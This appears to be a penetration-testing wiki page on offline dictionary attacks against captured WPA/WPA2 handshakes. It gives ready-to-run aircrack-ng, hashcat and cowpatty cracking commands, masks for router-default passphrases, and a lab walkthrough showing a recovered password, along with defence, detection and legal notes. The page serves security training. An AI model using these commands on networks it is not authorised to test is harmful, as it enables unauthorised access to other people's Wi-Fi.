# Dictionary Attacks

Offline recovery of a WPA/WPA2-PSK passphrase by testing candidate passwords from a wordlist against a captured four-way handshake, using aircrack-ng, hashcat, or cowpatty. Part of the [WPA/WPA2 Cracking](Readme.md) module.

## Overview

Once a [four-way handshake](Four-Way-Handshake-Capture.md) is captured, WPA/WPA2-PSK cracking is an entirely offline, password-guessing problem. A dictionary attack feeds candidate passphrases from a wordlist through the WPA key-derivation function and checks each against the captured MIC. Success depends almost entirely on whether the real passphrase is in (or reachable from) the wordlist — WPA2 itself is not broken, the weak human-chosen password is. CPU cracking with aircrack-ng is convenient; GPU cracking with hashcat is orders of magnitude faster; cowpatty and precomputed PMK tables trade disk for speed against a single SSID.

- Purely offline — no further contact with the AP or client
- Effectiveness = wordlist quality × cracking throughput
- Tools: `aircrack-ng` (CPU), `hashcat` (GPU), `cowpatty` (CPU + PMK tables)
- Passphrase is 8-63 characters, so pure brute force is usually infeasible — wordlists and rules win

---

## Theory

WPA2-PSK derives the Pairwise Master Key with PBKDF2:

```text
PMK = PBKDF2(HMAC-SHA1, passphrase, SSID, 4096 iterations, 256 bits)
```

The SSID is the salt and 4096 iterations deliberately slow each guess. From the PMK plus the two nonces and MACs in the handshake, the cracker derives the PTK, computes the MIC over EAPOL message 2, and compares it to the captured MIC. A match means the guessed passphrase is correct.

Two consequences shape the attack:

1. **The SSID salts the PMK.** A PMK computed for `HomeNet` is useless against `CorpWifi`, so generic rainbow tables don't work — precomputation must be per-SSID (see [Rainbow-Tables-and-PMK-Precomputation](../Cowpatty-and-Hash-Table-Attacks/Rainbow-Tables-and-PMK-Precomputation.md)).
2. **PBKDF2 is expensive.** 4096 SHA1 iterations per guess cap throughput. This is why GPUs (thousands of parallel cores) dramatically outperform CPUs, and why long/random passphrases stay safe — the keyspace is simply too large to enumerate.

> **Note:** WPA2's math is sound; the attack succeeds only when the human picked a guessable password. The wordlist, not the cipher, is the battleground.

---

## How It Works

1. Start from a verified handshake capture (`.cap`) with at least M1 + M2.
2. (For hashcat) convert the capture to the `22000` hash format.
3. Select a wordlist appropriate to the target (locale, org, known patterns).
4. Optionally apply mangling rules or masks to expand the wordlist.
5. Run the cracker; each candidate is hashed (PMK → PTK → MIC) and compared.
6. On a match the passphrase is printed; otherwise the wordlist is exhausted and you refine it.

---

## Commands

### aircrack-ng (CPU)

```bash
aircrack-ng /tmp/handshake-01.cap -w /usr/share/wordlists/rockyou.txt
```

Specify the BSSID if the capture holds several networks:

```bash
aircrack-ng -b <AP_MAC> -w /usr/share/wordlists/rockyou.txt /tmp/handshake-01.cap
```

### hashcat (GPU) — mode 22000

Convert first with hcxtools:

```bash
hcxpcapngtool /tmp/handshake-01.cap -o /tmp/handshake.hc22000
```

Straight dictionary attack:

```bash
hashcat -m 22000 /tmp/handshake.hc22000 /usr/share/wordlists/rockyou.txt
```

Dictionary + rules (mangling):

```bash
hashcat -m 22000 /tmp/handshake.hc22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

Mask attack (e.g. 8 digits, common for router defaults):

```bash
hashcat -m 22000 -a 3 /tmp/handshake.hc22000 ?d?d?d?d?d?d?d?d
```

Show a cracked result:

```bash
hashcat -m 22000 /tmp/handshake.hc22000 --show
```

### cowpatty (CPU, with optional PMK table)

```bash
cowpatty -r /tmp/handshake-01.cap -f /usr/share/wordlists/rockyou.txt -s <SSID>
```

Precompute a PMK table for one SSID with genpmk, then crack fast:

```bash
genpmk -f rockyou.txt -d /tmp/pmk-CorpWifi -s "CorpWifi"
cowpatty -r /tmp/handshake-01.cap -d /tmp/pmk-CorpWifi -s "CorpWifi"
```

### Tool comparison

| Tool | Compute | Best for |
|---|---|---|
| aircrack-ng | CPU | Quick checks, no GPU available |
| hashcat | GPU | Fast bulk cracking, rules, masks |
| cowpatty | CPU + PMK table | Repeated attacks on one SSID |

---

## Example / Lab Walkthrough

Capture verified for SSID `AI-Test`, file `/tmp/ai-01.cap`.

Fast GPU pass with rules:

```bash
hcxpcapngtool /tmp/ai-01.cap -o /tmp/ai.hc22000
hashcat -m 22000 /tmp/ai.hc22000 /usr/share/wordlists/rockyou.txt -r best64.rule
```

```text
50d4f747824...:AI-Test:Summer2024!
Session..........: hashcat
Status...........: Cracked
```

Recover the plaintext:

```bash
hashcat -m 22000 /tmp/ai.hc22000 --show
```

```text
...:AI-Test:Summer2024!
```

The passphrase is `Summer2024!` — found because a rule mutated a dictionary word with a common year/suffix pattern.

---

## Best Practices

- Choose wordlists by context: `rockyou.txt` for a baseline, then org-, locale-, and topic-specific lists (see [Custom-Wordlist-Generation](../Cowpatty-and-Hash-Table-Attacks/Custom-Wordlist-Generation.md)).
- Apply rules (`best64`, `d3ad0ne`) before jumping to raw brute force — most human passwords are dictionary words with predictable mangling.
- Use masks for known structures (ISP default = 8-10 digits, `?u?l?l?l?l?d?d?d?d`, etc.).
- Prefer hashcat with a GPU for anything beyond a small list; benchmark with `hashcat -b -m 22000`.
- For repeated work on one SSID, precompute PMKs (cowpatty/airolib-ng) so future cracks skip PBKDF2.
- Keep an untouched copy of the original capture; convert copies only.

---

## Security Considerations

- A dictionary attack only reflects offensive value — it proves the passphrase, not a protocol flaw.
- Defence is a long, random passphrase (15+ chars) that cannot be reached by wordlist + rules.
- WPA3-SAE resists offline dictionary attacks entirely, even with the handshake captured.
- WPA2-Enterprise (802.1X) removes the shared PSK, eliminating this attack class.

**Detection (blue team):** The crack itself is offline and generates no traffic, so there is nothing to detect on the wire. Detection therefore focuses on the precursor — the deauthentication burst and handshake capture that precede it. A [WIDS](../Enterprise-Wireless-Security-and-Reporting/Wireless-Intrusion-Detection-Systems.md) flagging floods of deauth/disassoc frames or rogue monitor-mode interfaces is the practical control (see [Wireless-DoS-Mitigation](../Wireless-Denial-of-Service-Attacks/Wireless-DoS-Mitigation.md)).

**Mitigation:** Enforce a long, random passphrase (15+ characters) beyond wordlist + rule reach, migrate to WPA3-SAE (offline-dictionary resistant), or move to WPA2/WPA3-Enterprise to remove the shared PSK entirely.

> **Warning:** Cracking captured handshakes is lawful only against networks you own or have explicit written authorisation to test.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| "Packets contained no valid handshake" | Incomplete capture (no M2) | Recapture; verify EAPOL M2/MIC present |
| hashcat: "No hashes loaded" | Bad conversion | Re-run `hcxpcapngtool`; check `.hc22000` non-empty |
| Exhausted, not cracked | Passphrase not in list | Add rules/masks or a better wordlist |
| Very slow on aircrack-ng | CPU-only PBKDF2 | Switch to hashcat GPU mode 22000 |
| cowpatty fails on SSID | Wrong `-s` SSID | Match SSID exactly (case-sensitive) |
| Wrong network cracked | Multiple BSSIDs in cap | Pin with `-b <AP_MAC>` (aircrack-ng) |

---

## References

- Aircrack-ng cracking WPA/WPA2: https://www.aircrack-ng.org/doku.php?id=cracking_wpa
- hashcat mode 22000 (WPA-PBKDF2-PMKID+EAPOL): https://hashcat.net/wiki/
- cowpatty: https://github.com/joswr1ght/cowpatty

---

## Related
- [WPA/WPA2 Cracking](Readme.md) — parent module index
- [WPA-and-WPA2-Cracking](WPA-and-WPA2-Cracking.md) — parent WPA/WPA2 attack workflow
- [Four-Way-Handshake-Capture](Four-Way-Handshake-Capture.md) — produces the handshake this attack consumes
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — CPU dictionary cracker
- [Hashcat-WPA-WPA2-Cracking](../Cowpatty-and-Hash-Table-Attacks/Hashcat-WPA-WPA2-Cracking.md) — GPU cracking with rules and masks
- [Cowpatty](../Cowpatty-and-Hash-Table-Attacks/Cowpatty.md) — CPU cracker with PMK-table support
- [Rainbow-Tables-and-PMK-Precomputation](../Cowpatty-and-Hash-Table-Attacks/Rainbow-Tables-and-PMK-Precomputation.md) — per-SSID PMK precomputation for speed
- [Custom-Wordlist-Generation](../Cowpatty-and-Hash-Table-Attacks/Custom-Wordlist-Generation.md) — building targeted wordlists
